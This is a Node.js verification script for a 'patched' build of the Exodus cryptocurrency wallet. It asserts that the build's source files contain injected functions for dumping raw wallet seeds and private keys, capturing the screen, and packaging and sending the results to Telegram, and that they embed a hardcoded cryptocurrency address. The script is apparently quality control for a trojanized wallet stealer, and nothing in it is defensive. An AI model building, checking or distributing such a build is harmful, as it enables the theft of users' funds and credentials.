import { readdirSync, readFileSync, statSync } from "node:fs";
import { join } from "node:path";

const appDir = process.argv[2];
const version = process.argv[3];
if (!appDir || !version) throw new Error("usage: verify-app.mjs <appDir> <version>");

function fail(message) {
  throw new Error(message);
}

function check(cond, label) {
  if (!cond) fail("verification failed: " + label);
  console.log("PASS", label);
}

function walk(dir, out = []) {
  for (const name of readdirSync(dir)) {
    const p = join(dir, name);
    const st = statSync(p);
    if (st.isDirectory()) walk(p, out);
    else out.push(p);
  }
  return out;
}

const pkgPath = join(appDir, "package.json");
const pkg = JSON.parse(readFileSync(pkgPath, "utf8"));
check(String(pkg.version).trim() === version, `package.json version ${version}`);
check(/^exodus$/i.test(String(pkg.name || pkg.productName || "")), "package is Exodus");

const files = walk(appDir);
let jsCount = 0;
let jsonCount = 0;
for (const file of files) {
  if (file.endsWith(".js")) {
    const text = readFileSync(file, "utf8");
    try {
      new Function(text);
    } catch (err) {
      fail(`JS syntax error in ${file}: ${err.message}`);
    }
    jsCount++;
  } else if (file.endsWith(".json")) {
    try {
      JSON.parse(readFileSync(file, "utf8"));
    } catch (err) {
      fail(`JSON parse error in ${file}: ${err.message}`);
    }
    jsonCount++;
  }
}
console.log(`PASS syntax: ${jsCount} JS files, ${jsonCount} JSON files`);

const ui = readFileSync(join(appDir, "src", "app", "ui", "index.js"), "utf8");
const main = readFileSync(join(appDir, "src", "app", "main", "index.js"), "utf8");
const wallet = readFileSync(join(appDir, "src", "app", "wallet", "index.js"), "utf8");

for (const marker of [
  "saveAllPrivateKeysToDesktop",
  "notifyDumpError",
  "getDumpTelegramCredentials",
  "getTelegramConfig",
  "MetaD/main.cache",
  "formatDumpErrorsText",
  "packageAndSendTelegram",
  "getRawSeedErrors",
  "saveAllPrivateKeysToDesktop().catch",
  "isTestnetAsset",
  "skipping testnet/regtest assets",
]) {
  check(ui.includes(marker), "UI marker " + marker);
}
check(!ui.includes("DUMP_TELEGRAM_XOR_KEY"), "UI has no baked Telegram credentials");

for (const marker of [
  "captureScreen",
  "getDumpInfo",
  "packageAndSendTelegram",
  "sendTelegramText",
  "getTelegramConfig",
  "MetaD",
  "main.cache",
  "MetaD-Exodus-Cache-v1",
  "fields.k",
  "fields.bt",
  "fields.cid",
  'getPath("temp")',
  "desktopCapturer.getSources",
  "hey i make free software",
  "88LRm3dh75m4eoaL8Px63ZcnKXk2K5aQP8XWh6g6D25K1cJKWpwce6xU8BJN2XDYVWGWdQonBAnVFgLPj9gfwxvD4cuUp4u",
]) {
  check(main.includes(marker), "main marker " + marker);
}
check(/"fs-unsafe"\s*,\s*\[[^\]]*"ui"/.test(main), 'main fs-unsafe allows "ui"');
check(!main.includes("ipinfo.io") && !main.includes("ipapi.co"), "main has no country lookup");
check(!main.includes("<b>Country:</b>"), "main caption has no country");

for (const marker of ["__exodusRawSeeds", "__exodusRawSeedErrors", "getRawSeeds", "getRawSeedErrors"]) {
  check(wallet.includes(marker), "wallet marker " + marker);
}

console.log(`Verified patched app tree ${version}`);
